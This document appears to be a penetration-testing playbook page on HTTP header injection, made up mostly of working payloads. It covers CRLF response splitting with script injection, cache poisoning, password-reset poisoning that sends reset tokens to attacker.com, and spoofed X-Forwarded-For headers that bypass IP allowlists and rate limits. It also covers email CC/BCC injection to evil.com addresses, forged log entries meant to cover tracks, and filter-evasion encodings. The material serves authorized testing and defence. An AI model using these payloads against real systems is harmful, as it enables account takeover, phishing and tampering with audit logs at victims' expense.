# HTTP Header Injection

> **OWASP Mapping:** WSTG-INPV-15 — Testing for HTTP Splitting/Smuggling
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-113
> **Detection Risk:** Medium
> **Impact Risk:** Medium

---

## Strategic Overview

Header injection vulnerabilities occur when user input is incorporated into HTTP response headers without proper sanitization. The most impactful variant is CRLF injection (Carriage Return Line Feed — `\r\n`), which allows attackers to inject arbitrary headers or even split the HTTP response to inject a completely new response body.

Beyond CRLF, header injection encompasses host header attacks, X-Forwarded-For manipulation, and email header injection. These vulnerabilities are frequently overlooked in assessments because they require understanding of HTTP protocol mechanics and often manifest in non-obvious ways such as cache poisoning, password reset hijacking, and access control bypass.

## Technical Deep-Dive

### CRLF Injection

HTTP headers are separated by CRLF sequences (`\r\n` or `%0d%0a`). If user input is reflected in a response header, injecting CRLF characters creates new headers.

#### Detection

```http
# Test in any parameter that reflects in response headers
# Common locations: redirect URLs, cookie values, language selectors

# Basic CRLF test
GET /redirect?url=http://example.com%0d%0aInjected-Header:true HTTP/1.1

# If the response contains:
# Location: http://example.com
# Injected-Header: true
# --> Vulnerable to CRLF injection

# Variations to bypass filters
%0d%0a                    # Standard CRLF
%0a                       # LF only (works on some servers)
%0d                       # CR only
%E5%98%8A%E5%98%8D        # Unicode CRLF (UTF-8 encoded \u560a\u560d)
\r\n                      # Literal (if server interprets escape sequences)
%c0%8d%c0%8a              # Overlong UTF-8 encoding
```

#### Cookie Injection via CRLF

```http
# Inject Set-Cookie header
GET /page?lang=en%0d%0aSet-Cookie:%20admin=true HTTP/1.1

# Response:
# HTTP/1.1 200 OK
# Content-Language: en
# Set-Cookie: admin=true
```

#### XSS via CRLF (Response Splitting)

```http
# Inject double CRLF to start response body, then inject HTML/JavaScript
GET /redirect?url=%0d%0a%0d%0a<script>alert(document.cookie)</script> HTTP/1.1

# Or inject Content-Type header first
GET /redirect?url=%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script> HTTP/1.1

# Response:
# HTTP/1.1 302 Found
# Location:
# Content-Type: text/html
#
# <script>alert(1)</script>
```

#### HTTP Response Splitting for Cache Poisoning

```http
# Inject a complete second response to poison web cache
GET /redirect?url=%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a<html>Poisoned</html> HTTP/1.1

# This creates two responses:
# Response 1: Original redirect with empty body
# Response 2: Attacker-controlled HTML
# The cache may associate the second response with the next request
```

### Host Header Injection

The Host header is trusted by many applications for URL generation, routing, and access control decisions.

#### Password Reset Poisoning

```http
# Step 1: Request password reset for victim's account
POST /reset-password HTTP/1.1
Host: attacker.com
Content-Type: application/x-www-form-urlencoded

email=victim@corp.local

# If the application uses the Host header to generate the reset link:
# Email sent to victim contains: https://attacker.com/reset?token=SECRET_TOKEN
# Victim clicks link -> token sent to attacker's server

# Variations when simple Host override is blocked:

# X-Forwarded-Host (trusted by many reverse proxy setups)
POST /reset-password HTTP/1.1
Host: legitimate.com
X-Forwarded-Host: attacker.com

email=victim@corp.local

# X-Host
POST /reset-password HTTP/1.1
Host: legitimate.com
X-Host: attacker.com

# X-Forwarded-Server
Host: legitimate.com
X-Forwarded-Server: attacker.com

# Absolute URL in request line
POST http://attacker.com/reset-password HTTP/1.1
Host: legitimate.com

# Duplicate Host header
Host: legitimate.com
Host: attacker.com

# Host with port
Host: legitimate.com:@attacker.com

# Host header wrapping
Host: legitimate.com
 attacker.com
```

#### Web Cache Poisoning via Host Header

```http
# Inject Host header that modifies cached response
GET /static/main.js HTTP/1.1
Host: attacker.com

# If the application generates absolute URLs using Host header:
# Cached response may contain links to attacker.com
# All subsequent users receive poisoned cached page

# Cache key manipulation
GET /page HTTP/1.1
Host: legitimate.com
X-Forwarded-Host: attacker.com

# Some caches key on Host but the application uses X-Forwarded-Host for URL generation
```

#### SSRF via Host Header

```http
# Route request to internal services
GET /api/data HTTP/1.1
Host: internal-api.corp.local

# Or target cloud metadata
GET / HTTP/1.1
Host: 169.254.169.254

# In some reverse proxy configurations, the Host header determines backend routing
```

#### Access Control Bypass

```http
# Admin panel restricted by Host header check
GET /admin HTTP/1.1
Host: localhost

GET /admin HTTP/1.1
Host: 127.0.0.1

GET /admin HTTP/1.1
Host: legitimate.com
X-Forwarded-For: 127.0.0.1
```

### X-Forwarded-For / X-Forwarded-Host Injection

Applications behind load balancers often trust these headers for client identification.

#### IP-Based Access Control Bypass

```http
# Bypass IP whitelist checks
GET /admin HTTP/1.1
X-Forwarded-For: 127.0.0.1

# Multiple headers (application may use first or last)
X-Forwarded-For: 127.0.0.1
X-Forwarded-For: REAL_IP

# Chained values
X-Forwarded-For: 127.0.0.1, 10.0.0.1, REAL_IP

# Alternative headers (try each one)
X-Real-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
X-Custom-IP-Authorization: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
Forwarded: for=127.0.0.1
```

#### Rate Limiting Bypass

```http
# Rotate X-Forwarded-For to bypass rate limiting
POST /login HTTP/1.1
X-Forwarded-For: 1.1.1.1
# ... next request
X-Forwarded-For: 1.1.1.2
# ... next request
X-Forwarded-For: 1.1.1.3

# Some applications rate-limit per X-Forwarded-For value
```

#### Geographic Restriction Bypass

```http
# If the application uses IP geolocation from X-Forwarded-For
X-Forwarded-For: US_IP_ADDRESS
# May bypass geographic content restrictions
```

### Email Header Injection

Applications that send emails (contact forms, newsletters, password resets) may be vulnerable to email header injection.

#### CC/BCC Injection

```
# In email "From" or "Subject" fields:
victim@corp.local%0ACc:attacker@evil.com
victim@corp.local%0ABcc:attacker@evil.com
victim@corp.local%0d%0ACc:attacker@evil.com

# Multiple recipients
victim@corp.local%0ACc:attacker1@evil.com%0ABcc:attacker2@evil.com

# With name encoding
victim@corp.local%0ACc:%22Attacker%22%20<attacker@evil.com>
```

#### Email Body Injection

```
# Inject additional content into email body
victim@corp.local%0A%0AThis is injected email content
victim@corp.local%0d%0a%0d%0aInjected body text

# Inject MIME boundary to attach content
victim@corp.local%0AContent-Type: multipart/mixed; boundary=abc%0A--abc%0AContent-Type: text/html%0A%0A<html>Phishing content</html>%0A--abc--
```

#### Subject Line Manipulation

```
# In contact form "name" field if it reaches Subject header:
Name%0ASubject: Urgent - Your Account Compromised

# Inject Reply-To
Name%0AReply-To: attacker@evil.com
```

### Log Injection

Inject content into application logs via HTTP headers to forge log entries or inject malicious content.

```http
# User-Agent log injection
GET /page HTTP/1.1
User-Agent: Mozilla/5.0%0d%0a[2026-03-07 12:00:00] INFO: Admin login successful from 10.0.0.1

# Referer log injection
GET /page HTTP/1.1
Referer: http://example.com%0d%0a[2026-03-07 12:00:00] INFO: User deleted account

# X-Forwarded-For log injection
GET /page HTTP/1.1
X-Forwarded-For: 127.0.0.1%0d%0a[FAKE LOG ENTRY] Admin authenticated
```

**Impact of log injection:**
- Forge audit trails to cover tracks
- Inject XSS into log viewing interfaces (if logs rendered as HTML)
- Trigger log-based alerting rules with false events
- SIEM confusion and alert fatigue

### Newline Injection in Other Contexts

```
# Cookie values
Set-Cookie: lang=en%0d%0aSet-Cookie:%20admin=true

# Redirect Location
Location: http://example.com%0d%0aContent-Type: text/html%0d%0a%0d%0a<script>alert(1)</script>

# Content-Disposition (file download)
Content-Disposition: attachment; filename="report%0d%0a%0d%0a<html>XSS</html>"
```

### Burp Suite Integration

- **Repeater:** Primary tool for header injection testing
  - Manually add CRLF sequences to parameters reflected in headers
  - Test Host header variations for password reset and cache poisoning
  - Add X-Forwarded-For and alternatives for access control bypass
- **Match and Replace:** Consistently inject headers across all requests
  - Add `X-Forwarded-For: 127.0.0.1` to every request
  - Modify Host header for all requests in scope
- **Intruder:** Fuzz multiple header injection points
  - Test all X-Forwarded-* header variations
  - Cycle through IP addresses for rate limit bypass
- **Scanner:** Active scan detects some CRLF injection and Host header issues
- **Collaborator:** Detect out-of-band Host header injection
  - Set Host to Collaborator domain during password reset
  - Monitor for token leakage via DNS/HTTP callbacks

## Detection & Mitigation Awareness

**Detection indicators:**
- WAF rules blocking CRLF characters (`%0d`, `%0a`) in input
- Reverse proxy stripping or normalizing X-Forwarded-* headers
- Application logs capturing unusual Host header values
- Web cache monitoring for poisoned entries
- Email gateway detecting injected headers

**Evasion considerations:**
- Unicode CRLF variants bypass many ASCII-focused filters
- Double encoding may bypass single-decode WAF rules
- Some applications filter `\r\n` but not `\n` alone
- Host header attacks may work through alternative headers even when Host is validated
- Test both `%0d%0a` and `%0a` independently

## Cross-References

- [Password Reset Flaws](../04-authentication-attacks/password-reset-flaws.md) — Host header poisoning for password reset token theft
- [SSRF](../08-server-side-attacks/ssrf.md) — Host header SSRF via reverse proxy routing

## References

- OWASP Testing Guide: WSTG-INPV-15 - Testing for HTTP Splitting/Smuggling
- PortSwigger Web Security Academy: HTTP Host Header Attacks
- PortSwigger Research: Practical HTTP Header Smuggling
- PayloadsAllTheThings: CRLF Injection
- James Kettle: "Cracking the Lens: Targeting HTTP's Hidden Attack Surface"
- HackTricks: CRLF Injection, Host Header Injection
